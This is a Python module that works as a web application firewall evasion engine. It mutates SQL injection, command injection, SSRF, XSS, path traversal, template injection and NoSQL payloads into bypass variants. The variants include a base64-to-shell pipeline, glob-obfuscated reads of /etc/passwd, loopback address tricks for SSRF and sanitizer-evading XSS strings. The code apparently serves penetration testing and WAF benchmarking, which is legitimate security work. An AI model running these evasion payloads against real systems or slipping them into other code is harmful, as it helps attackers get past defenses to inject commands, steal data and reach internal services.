"""WAF evasion transformation and payload mutation engine.

Generates multi-technique evasion variants (comment slicing, double-URL encoding,
unicode escapes, decimal IP representations, alternative syntax) inspired by
production WAF benchmarking and penetration testing methodologies (e.g. nemesida-waf/waf-bypass).
"""

from __future__ import annotations

import base64
import re


def _ip_to_decimal(ip_str: str) -> int | None:
    parts = ip_str.split(".")
    if len(parts) != 4:
        return None
    try:
        octets = [int(p) for p in parts]
        if all(0 <= o <= 255 for o in octets):
            return (octets[0] << 24) + (octets[1] << 16) + (octets[2] << 8) + octets[3]
    except ValueError:
        return None
    return None


def _ip_to_hex(ip_str: str) -> str | None:
    parts = ip_str.split(".")
    if len(parts) != 4:
        return None
    try:
        octets = [int(p) for p in parts]
        if all(0 <= o <= 255 for o in octets):
            return ".".join(f"0x{o:02x}" for o in octets)
    except ValueError:
        return None
    return None


def _ip_to_octal(ip_str: str) -> str | None:
    parts = ip_str.split(".")
    if len(parts) != 4:
        return None
    try:
        octets = [int(p) for p in parts]
        if all(0 <= o <= 255 for o in octets):
            return ".".join(f"0{o:o}" for o in octets)
    except ValueError:
        return None
    return None


def _mutate_sqli(payload: str) -> list[dict[str, str]]:
    variants: list[dict[str, str]] = []

    # 1. Inline comment slicing
    comment_payload = re.sub(r"\s+", "/**/", payload)
    keywords = ("SELECT", "UNION", "FROM", "WHERE", "ORDER", "GROUP", "AND", "OR")
    for kw in keywords:
        pattern = re.compile(rf"\b{kw}\b", re.IGNORECASE)
        replacement = kw[: len(kw) // 2] + "/**/" + kw[len(kw) // 2 :]
        comment_payload = pattern.sub(replacement, comment_payload)
    variants.append(
        {
            "technique": "comment_slicing",
            "payload": comment_payload,
            "description": "Splits SQL keywords and whitespace with inline C-style comments.",
        }
    )

    # 2. Double URL encoding
    double_encoded = (
        payload.replace("'", "%2527")
        .replace('"', "%2522")
        .replace(" ", "%2520")
        .replace("#", "%2523")
        .replace("--", "%252d%252d")
    )
    variants.append(
        {
            "technique": "double_url_encoding",
            "payload": double_encoded,
            "description": (
                "Double URL-encodes critical SQL punctuation for multi-tier decode gaps."
            ),
        }
    )

    # 3. Line-break whitespace substitution
    newline_payload = re.sub(r"\s+", "%0A", payload)
    variants.append(
        {
            "technique": "line_break_whitespace",
            "payload": newline_payload,
            "description": (
                "Substitutes spaces with URL-encoded newlines to bypass single-line regex."
            ),
        }
    )

    # 4. Alternative operators (BETWEEN / LIKE)
    alt_op = re.sub(r"(?i)\bOR\s+1\s*=\s*1\b", "OR 2 BETWEEN 1 AND 3", payload)
    alt_op = re.sub(r"(?i)\bAND\s+1\s*=\s*1\b", "AND 2 BETWEEN 1 AND 3", alt_op)
    if alt_op != payload:
        variants.append(
            {
                "technique": "alternative_operators",
                "payload": alt_op,
                "description": "Replaces standard boolean 1=1 tautology with BETWEEN range logic.",
            }
        )

    # 5. Hex string literals
    def _hex_repl(m: re.Match[str]) -> str:
        raw_text = m.group(1)
        return "0x" + raw_text.encode("utf-8").hex()

    hex_payload = re.sub(r"'([a-zA-Z0-9_\-\.@]+)'", _hex_repl, payload)
    if hex_payload != payload:
        variants.append(
            {
                "technique": "hex_string_encoding",
                "payload": hex_payload,
                "description": "Converts quoted string literals to hex literals to bypass quotes.",
            }
        )

    # 6. Case alternation
    case_swapped = "".join(
        c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(payload)
    )
    variants.append(
        {
            "technique": "case_alternation",
            "payload": case_swapped,
            "description": "Alternates uppercase and lowercase characters across SQL keywords.",
        }
    )

    return variants


def _mutate_rce(payload: str) -> list[dict[str, str]]:
    variants: list[dict[str, str]] = []

    # 1. $IFS$9 space replacement
    ifs_payload = re.sub(r"\s+", "$IFS$9", payload)
    variants.append(
        {
            "technique": "ifs_space_replacement",
            "payload": ifs_payload,
            "description": "Replaces spaces with bash internal field separator $IFS$9.",
        }
    )

    # 2. Brace expansion
    tokens = payload.strip().split()
    if len(tokens) >= 2:
        brace_payload = f"{{{','.join(tokens)}}}"
        variants.append(
            {
                "technique": "brace_expansion",
                "payload": brace_payload,
                "description": "Wraps command and arguments in shell brace expansion syntax.",
            }
        )

    # 3. Path quoting / concatenation
    def _quote_word(w: str) -> str:
        if len(w) > 3 and not w.startswith("-") and not w.startswith("$"):
            mid = len(w) // 2
            return f"{w[:mid]}''{w[mid:]}"
        return w

    quoted_payload = " ".join(_quote_word(w) for w in tokens)
    variants.append(
        {
            "technique": "quote_concatenation",
            "payload": quoted_payload,
            "description": "Splits binary paths and command names with empty quote literals.",
        }
    )

    # 4. Wildcard expansion
    wildcard_payload = re.sub(r"/bin/cat\b", "/bin/c?t", payload)
    wildcard_payload = re.sub(r"/etc/passwd\b", "/et?/pass*", wildcard_payload)
    if wildcard_payload != payload:
        variants.append(
            {
                "technique": "wildcard_expansion",
                "payload": wildcard_payload,
                "description": "Replaces static binary and file names with shell glob wildcards.",
            }
        )

    # 5. Base64 pipeline execution
    b64 = base64.b64encode(payload.encode("utf-8")).decode("utf-8")
    b64_payload = f"echo {b64}|base64 -d|sh"
    variants.append(
        {
            "technique": "base64_pipeline",
            "payload": b64_payload,
            "description": "Encodes entire command payload in base64 piped directly to shell.",
        }
    )

    # 6. Arithmetic Subshell Evaluation
    variants.append(
        {
            "technique": "arithmetic_subshell",
            "payload": "$(echo $((7919*8191)))",
            "description": (
                "Executes shell arithmetic subshell yielding deterministic canary value 64864529."
            ),
        }
    )

    # 7. CLI Argument Flag Injection
    variants.append(
        {
            "technique": "cli_argument_flag",
            "payload": "--help",
            "description": (
                "Injects standard CLI help flag to trigger command-line argument disclosures."
            ),
        }
    )

    # 8. Newline Command Delimiter
    variants.append(
        {
            "technique": "newline_delimiter",
            "payload": f"%0a{payload}%0a",
            "description": (
                "Prepend and append URL-encoded newline (%0a) to bypass line-anchored filters."
            ),
        }
    )

    return variants


def _mutate_ssrf(payload: str) -> list[dict[str, str]]:
    variants: list[dict[str, str]] = []
    ip_match = re.search(r"\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b", payload)

    if ip_match:
        ip = ip_match.group(1)
        dec_ip = _ip_to_decimal(ip)
        hex_ip = _ip_to_hex(ip)
        oct_ip = _ip_to_octal(ip)

        if dec_ip is not None:
            variants.append(
                {
                    "technique": "decimal_ip",
                    "payload": payload.replace(ip, str(dec_ip)),
                    "description": "Converts dotted-quad IP address into unsigned 32-bit decimal.",
                }
            )
        if hex_ip is not None:
            variants.append(
                {
                    "technique": "hex_ip",
                    "payload": payload.replace(ip, hex_ip),
                    "description": "Converts dotted-quad IP octets into hexadecimal notation.",
                }
            )
        if oct_ip is not None:
            variants.append(
                {
                    "technique": "octal_ip",
                    "payload": payload.replace(ip, oct_ip),
                    "description": (
                        "Converts dotted-quad IP octets into zero-prefixed octal notation."
                    ),
                }
            )
        variants.append(
            {
                "technique": "ipv6_dual_mapping",
                "payload": payload.replace(ip, f"[::ffff:{ip}]"),
                "description": "Encapsulates IPv4 address inside IPv6 dual-stack literal mapping.",
            }
        )
        variants.append(
            {
                "technique": "dns_rebinding_wildcard",
                "payload": payload.replace(ip, f"{ip}.nip.io"),
                "description": "Appends nip.io wildcard DNS hostname resolving back to target IP.",
            }
        )
        if ip == "127.0.0.1":
            variants.append(
                {
                    "technique": "zero_ip_loopback",
                    "payload": payload.replace("127.0.0.1", "0.0.0.0"),
                    "description": "Bypasses loopback regex using 0.0.0.0 routing to localhost.",
                }
            )
            variants.append(
                {
                    "technique": "short_ip_loopback",
                    "payload": payload.replace("127.0.0.1", "127.1"),
                    "description": "Uses short-form loopback notation 127.1 parsed as 127.0.0.1.",
                }
            )
            variants.append(
                {
                    "technique": "ipv6_localhost",
                    "payload": payload.replace("127.0.0.1", "[::1]"),
                    "description": "Uses IPv6 localhost literal [::1] to bypass IPv4 IP filters.",
                }
            )
            variants.append(
                {
                    "technique": "userinfo_confusion",
                    "payload": payload.replace("127.0.0.1", "expected-host.com@127.0.0.1"),
                    "description": (
                        "Injects expected domain as userinfo to trick prefix/domain parsers."
                    ),
                }
            )
    return variants


def _mutate_xss(payload: str) -> list[dict[str, str]]:
    variants: list[dict[str, str]] = []

    # 1. Tag case alternation
    case_tag = re.sub(
        r"(?i)<script>",
        "<sCrIpT>",
        re.sub(r"(?i)</script>", "</sCrIpT>", payload),
    )
    if case_tag != payload:
        variants.append(
            {
                "technique": "tag_case_alternation",
                "payload": case_tag,
                "description": (
                    "Alternates case inside script tags to bypass case-sensitive filters."
                ),
            }
        )

    # 2. SVG event handler
    variants.append(
        {
            "technique": "svg_event_handler",
            "payload": "<svg onload=alert(1)>",
            "description": "Executes JavaScript via SVG onload event without using script tags.",
        }
    )

    # 3. Details ontoggle handler
    variants.append(
        {
            "technique": "details_ontoggle",
            "payload": "<details open ontoggle=alert(1)>",
            "description": "Triggers immediate execution via HTML5 details ontoggle attribute.",
        }
    )

    # 4. Img onerror without parentheses
    variants.append(
        {
            "technique": "no_parentheses_execution",
            "payload": "<img src=x onerror=alert;throw 1>",
            "description": "Invokes alert handler without parentheses using throw statement.",
        }
    )

    # 5. Unicode escaped script tag
    variants.append(
        {
            "technique": "unicode_escaped_tag",
            "payload": payload.replace("<", "\\u003c").replace(">", "\\u003e"),
            "description": "Escapes angle brackets using JSON/JavaScript unicode sequences.",
        }
    )

    # 6. Attribute breakout autofocus
    variants.append(
        {
            "technique": "attribute_breakout_autofocus",
            "payload": '" autofocus onfocus=alert(1) x="',
            "description": (
                "Breaks out of double-quoted HTML attribute and triggers execution on focus."
            ),
        }
    )

    # 7. JavaScript template literal expression
    variants.append(
        {
            "technique": "template_literal_expression",
            "payload": "${alert(1)}",
            "description": (
                "Executes JavaScript expression inside ECMAScript 6 template string contexts."
            ),
        }
    )

    # 8. Client-side prototype pollution probe
    variants.append(
        {
            "technique": "prototype_pollution_probe",
            "payload": "__proto__[polluted]=true",
            "description": (
                "Injects object prototype pollution property targeting gadget libraries."
            ),
        }
    )

    # 9. Mutation XSS (mXSS) SVG/MathML namespace confusion
    variants.append(
        {
            "technique": "mxss_namespace_confusion",
            "payload": "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
            "description": (
                "Exploits XML/HTML parser namespace differentials to bypass DOM sanitizers."
            ),
        }
    )

    return variants


def _mutate_path_traversal(payload: str) -> list[dict[str, str]]:
    variants: list[dict[str, str]] = []

    # 1. Double URL encoded traversal
    double_traversal = payload.replace("../", "..%252f").replace("..\\", "..%255c")
    variants.append(
        {
            "technique": "double_url_encoding",
            "payload": double_traversal,
            "description": "Double URL-encodes directory traversal slashes for decoding layers.",
        }
    )

    # 2. Overlong UTF-8
    overlong = payload.replace("../", "..%c0%af")
    variants.append(
        {
            "technique": "overlong_utf8",
            "payload": overlong,
            "description": "Uses non-standard overlong UTF-8 %c0%af sequences for forward slashes.",
        }
    )

    # 3. Nested strip bypass
    nested = payload.replace("../", "....//")
    variants.append(
        {
            "technique": "nested_strip_bypass",
            "payload": nested,
            "description": "Uses ....// sequences so recursive strip of ../ leaves ../ intact.",
        }
    )

    # 4. Windows reverse slashes
    win_slash = payload.replace("../", "..\\")
    variants.append(
        {
            "technique": "windows_reverse_slashes",
            "payload": win_slash,
            "description": (
                "Uses Windows backslashes which underlying APIs normalize to path slashes."
            ),
        }
    )

    # 5. Encoded dot segments
    encoded_dots = payload.replace("../", "%2e%2e/").replace("..\\", "%2e%2e\\")
    variants.append(
        {
            "technique": "encoded_dots",
            "payload": encoded_dots,
            "description": "URL-encodes dots (%2e%2e/) to bypass string-matching regexes.",
        }
    )

    # 6. Full double-encoding of dots and slashes
    full_double = payload.replace("../", "%252e%252e%252f")
    variants.append(
        {
            "technique": "full_double_encoding",
            "payload": full_double,
            "description": (
                "Double encodes both dots and slashes (%252e%252e%252f) for multi-tier proxies."
            ),
        }
    )

    # 7. Semicolon matrix parameter delimiter (Tomcat / Spring Boot)
    semicolon_delim = payload.replace("../", "..;/")
    variants.append(
        {
            "technique": "semicolon_matrix_delimiter",
            "payload": semicolon_delim,
            "description": (
                "Injects semicolon matrix delimiter (..;/) targeting Spring/Tomcat normalization."
            ),
        }
    )

    return variants


def _mutate_ssti(payload: str) -> list[dict[str, str]]:
    variants: list[dict[str, str]] = []

    # 1. Syntax dialect conversion
    raw_inner = re.sub(r"^[${#<%\s]+|[}%>\s]+$", "", payload)
    variants.append(
        {
            "technique": "jinja_twig_syntax",
            "payload": f"{{{{{raw_inner}}}}}",
            "description": "Wraps expression in Jinja2 / Twig / Nunjucks double-brace syntax.",
        }
    )
    variants.append(
        {
            "technique": "mako_freemarker_syntax",
            "payload": f"${{{raw_inner}}}",
            "description": "Wraps expression in Mako / FreeMarker / Spring EL dollar-brace syntax.",
        }
    )
    variants.append(
        {
            "technique": "ruby_erb_syntax",
            "payload": f"<%= {raw_inner} %>",
            "description": "Wraps expression in Ruby ERB / EJS tag syntax.",
        }
    )

    # 2. Jinja2 attribute access evasion via attr() or dictionary indexing
    if "." in payload:
        attr_payload = re.sub(r"\.([a-zA-Z0-9_]+)", r"['\1']", payload)
        variants.append(
            {
                "technique": "bracket_attribute_access",
                "payload": attr_payload,
                "description": "Replaces dot attribute syntax with dictionary bracket indexing.",
            }
        )
        pipe_attr_payload = re.sub(r"\.([a-zA-Z0-9_]+)", r"|attr('\1')", payload)
        variants.append(
            {
                "technique": "pipe_attr_filter",
                "payload": pipe_attr_payload,
                "description": "Replaces dot attribute syntax with Jinja2 |attr() pipeline filter.",
            }
        )

    # 3. String concatenation for keyword evasion (e.g. '__class__')
    if "__" in payload:
        concat_payload = payload.replace("'__class__'", "('__'+'class__')")
        concat_payload = concat_payload.replace('"__class__"', '("__"+"class__")')
        concat_payload = concat_payload.replace(".__class__", "['__'+'class__']")
        if concat_payload != payload:
            variants.append(
                {
                    "technique": "string_concatenation",
                    "payload": concat_payload,
                    "description": (
                        "Splits sensitive magic attributes via string concatenation operators."
                    ),
                }
            )

    return variants


def _mutate_nosql(payload: str) -> list[dict[str, str]]:
    probe_val = payload or "__nonexistent__"
    return [
        {
            "technique": "nosql_not_equal",
            "payload": f'{{"$ne": "{probe_val}_nonexistent"}}',
            "description": "Injects MongoDB $ne operator to bypass equality matching.",
        },
        {
            "technique": "nosql_greater_than",
            "payload": '{"$gt": ""}',
            "description": "Injects MongoDB $gt operator matching any non-empty string value.",
        },
        {
            "technique": "php_nosql_bracket_array",
            "payload": f"[$ne]={probe_val}",
            "description": "Uses PHP bracket notation to deserialize into NoSQL operator array.",
        },
        {
            "technique": "nosql_where_tautology",
            "payload": "true, $where: '1 == 1'",
            "description": "Injects JavaScript $where clause tautology for MongoDB query evasion.",
        },
    ]


_DISPATCH = {
    "sqli": _mutate_sqli,
    "sql": _mutate_sqli,
    "sql_injection": _mutate_sqli,
    "rce": _mutate_rce,
    "command_injection": _mutate_rce,
    "cmd": _mutate_rce,
    "ssrf": _mutate_ssrf,
    "server_side_request_forgery": _mutate_ssrf,
    "xss": _mutate_xss,
    "cross_site_scripting": _mutate_xss,
    "path_traversal": _mutate_path_traversal,
    "lfi": _mutate_path_traversal,
    "directory_traversal": _mutate_path_traversal,
    "ssti": _mutate_ssti,
    "template_injection": _mutate_ssti,
    "nosql": _mutate_nosql,
    "nosql_injection": _mutate_nosql,
}


def generate_variants(
    payload: str,
    vulnerability_type: str = "sqli",
    target_waf: str | None = None,
) -> list[dict[str, str]]:
    """Generate WAF evasion variants for a specific vulnerability payload."""
    _ = target_waf
    vtype = (vulnerability_type or "sqli").strip().lower()
    raw = (payload or "").strip()
    if not raw:
        return []

    handler = _DISPATCH.get(vtype)
    if handler is not None:
        return handler(raw)

    return [
        {
            "technique": "double_url_encoding",
            "payload": raw.replace("'", "%2527").replace('"', "%2522").replace(" ", "%2520"),
            "description": "Generic double URL encoding for punctuation and spaces.",
        }
    ]
